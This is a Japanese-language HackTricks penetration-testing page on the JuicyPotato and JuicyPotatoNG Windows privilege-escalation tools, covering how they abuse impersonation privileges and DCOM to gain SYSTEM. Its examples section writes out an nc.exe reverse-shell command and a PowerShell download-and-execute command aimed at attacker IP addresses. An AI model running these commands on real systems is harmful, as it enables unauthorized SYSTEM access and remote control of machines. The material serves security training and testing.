# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotatoはレガシーです。通常、Windows 10 1803 / Windows Server 2016までのWindowsバージョンで動作します。Windows 10 1809 / Server 2019以降に導入されたMicrosoftの変更により、元の手法は機能しなくなりました。これらのビルド以降では、PrintSpoofer、RoguePotato、SharpEfsPotato/EfsPotato、GodPotatoなどの最新の代替手段を検討してください。最新の選択肢と使用方法については、以下のページを参照してください。

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato（特権を悪用する）<a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_少し味付けした_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_。つまり、少しの「ジュース」を加えた、**WindowsサービスアカウントからNT AUTHORITY\SYSTEMへの別のローカル権限昇格ツール**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>juicypotatoは[https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)からダウンロードできます

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>互換性に関する簡単な注意事項

- 現在のコンテキストにSeImpersonatePrivilegeまたはSeAssignPrimaryTokenPrivilegeがある場合、Windows 10 1803およびWindows Server 2016まで安定して動作します。
- Windows 10 1809 / Windows Server 2019以降では、Microsoftによるセキュリティ強化のため動作しません。これらのビルドでは、上記の代替手段を推奨します。

### 概要 <a href="#summary" id="summary"></a>

[**juicy-potatoのReadmeより**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG)とその[派生版](https://github.com/decoder-it/lonelypotato)は、次を基盤とする権限昇格チェーンを利用します。[`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [サービス](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) MiTMリスナーが`127.0.0.1:6666`で動作し、`SeImpersonate`または`SeAssignPrimaryToken`権限がある場合に使用できます。Windowsビルドの調査中に、`BITS`が意図的に無効化され、ポート`6666`が使用中になっている環境を発見しました。

そこで[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG)を武器化することにしました。**Juicy Potatoの登場です**。

> 理論については、[Rotten Potato - サービスアカウントからSYSTEMへの権限昇格](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)を参照し、リンクと参考文献をたどってください。<sup>[[4]](#references)</sup>

`BITS`以外にも、悪用可能なCOMサーバーがいくつかあります。必要な条件は次のとおりです。

1. 現在のユーザー（通常は偽装権限を持つ「サービスユーザー」）がインスタンス化できること
2. `IMarshal`インターフェイスを実装していること
3. 昇格されたユーザー（SYSTEM、Administratorなど）として実行されること

いくつかのWindowsバージョンでテストを行い、興味深い[CLSIDの一覧](http://ohpe.it/juicy-potato/CLSID/)を広範囲にわたって取得し、検証しました。

### ジューシーな詳細<a href="#juicy-details" id="juicy-details"></a>

JuicyPotatoでできること：<sup>[[1]](#references)</sup>

- **対象のCLSID** _任意のCLSIDを選択できます。_ [_こちら_](http://ohpe.it/juicy-potato/CLSID/) _OSごとに整理された一覧を確認できます。_
- **COMリスニングポート** _（マーシャリング時にハードコードされた6666ではなく）任意のCOMリスニングポートを指定できます_
- **COMリスニングIPアドレス** _任意のIPアドレスでサーバーをバインドできます_
- **プロセス作成モード** _偽装したユーザーの権限に応じて、次から選択できます：_
  - `CreateProcessWithToken`（`SeImpersonate`が必要）
  - `CreateProcessAsUser`（`SeAssignPrimaryToken`が必要）
  - `both`
- **起動するプロセス** _エクスプロイトに成功した場合に起動する実行ファイルまたはスクリプトを指定できます_
- **プロセス引数** _起動するプロセスの引数をカスタマイズできます_
- **RPCサーバーアドレス** _ステルス性を重視する場合、外部RPCサーバーに認証できます_
- **RPCサーバーポート** _外部サーバーへの認証が必要で、ファイアウォールによってポート`135`がブロックされている場合に便利です…_
- **テストモード** _主にCLSIDのテストなどに使用します。DCOMを作成し、トークンのユーザーを表示します。テスト方法は_ [_こちら_](http://ohpe.it/juicy-potato/Test/)

### 使い方<a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### 最後に<a href="#final-thoughts" id="final-thoughts"></a>

[**juicy-potatoのReadmeより**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**：**<sup>[[1]](#references)</sup>

ユーザーに`SeImpersonate`または`SeAssignPrimaryToken`の権限があれば、あなたは**SYSTEM**です。

これらすべてのCOMサーバーの悪用を防ぐのは、ほぼ不可能です。`DCOMCNFG`を使ってこれらのオブジェクトのアクセス許可を変更する方法も考えられますが、幸運を祈ります。かなり難しい作業になるでしょう。

実際の解決策は、`* SERVICE`アカウントで実行される機密性の高いアカウントやアプリケーションを保護することです。`DCOM`を停止すれば、このエクスプロイトを確実に阻止できますが、基盤となるOSに深刻な影響を及ぼす可能性があります。

出典：[http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG（2022年以降）

JuicyPotatoNGは、次の手法を組み合わせることで、最新のWindows上にJuicyPotato方式のローカル権限昇格を再び実装します：<sup>[[2]](#references)</sup>
- DCOMのOXID解決を、選択したポート上のローカルRPCサーバーに対して行い、従来のハードコードされた127.0.0.1:6666のリスナーを回避します。
- SSPIフックで受信したSYSTEM認証を取得して偽装します。RpcImpersonateClientは不要で、SeAssignPrimaryTokenPrivilegeしかない場合でもCreateProcessAsUserを使用できます。
- DCOM アクティベーションの制約を満たすための手法（例：PrintNotify / ActiveX Installer Service クラスを対象とする場合の、以前の INTERACTIVE グループ要件）。

重要な注意点（ビルド間で挙動が変化）：<sup>[[2]](#references)</sup>
- 2022年9月：サポート対象の Windows 10/11 および Server を対象に、「INTERACTIVE トリック」を使う初期の手法が機能しました。
- 2023年1月、作者による更新：その後、Microsoft は INTERACTIVE トリックをブロックしました。作者の投稿によると、別の CLSID（{A9819296-E5B3-4E67-8226-5E72CE9E1FB7}）を使えばエクスプロイトが再び可能になりますが、Windows 11 / Server 2022 でのみ機能します。

基本的な使い方（その他のフラグはヘルプを参照）：

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

従来の JuicyPotato が修正済みの Windows 10 1809 / Server 2019 を対象とする場合は、上部にリンクされている代替手段（RoguePotato、PrintSpoofer、EfsPotato/GodPotato など）を使用してください。ビルドやサービスの状態によっては、NG が適している場合もあります。

## <span class="translation-source-anchor" id="examples"></span>例

注：試す CLSID の一覧は[このページ](https://ohpe.it/juicy-potato/CLSID/)をご覧ください。

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>nc.exe でリバースシェルを取得する

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>PowerShell リバースシェル

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>新しい CMD を起動する（RDP アクセスがある場合）

![PowerShell リバースシェル - 新しい CMD を起動する（RDP アクセスがある場合）：新しい CMD を起動する（RDP アクセスがある場合）](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID に関する問題

JuicyPotato が使用するデフォルトの CLSID は**機能しないことが多く**、エクスプロイトに失敗します。通常、**動作する CLSID**を見つけるには何度か試す必要があります。特定のオペレーティングシステムで試す CLSID の一覧を入手するには、こちらのページをご覧ください：

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**CLSID の確認**

まず、juicypotato.exe 以外にもいくつかの実行ファイルが必要です。

[Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) をダウンロードして PowerShell セッションに読み込み、[GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1) をダウンロードして実行します。このスクリプトにより、テスト可能な CLSID の一覧が作成されます。

[test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)をダウンロードし（CLSID 一覧と juicypotato 実行ファイルへのパスを変更して）、実行します。すべての CLSID を順に試し、**ポート番号が変わったら、その CLSID が機能したことを意味します**。

動作する CLSID を**確認する**には、**-c パラメーターを使用します**

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Juicy Potato README（ohpe/juicy-potato）](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [JuicyPotato に再挑戦：JuicyPotatoNG（decoder.it）](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato プロジェクトページ（ohpe.it）](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - サービスアカウントから SYSTEM への権限昇格](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
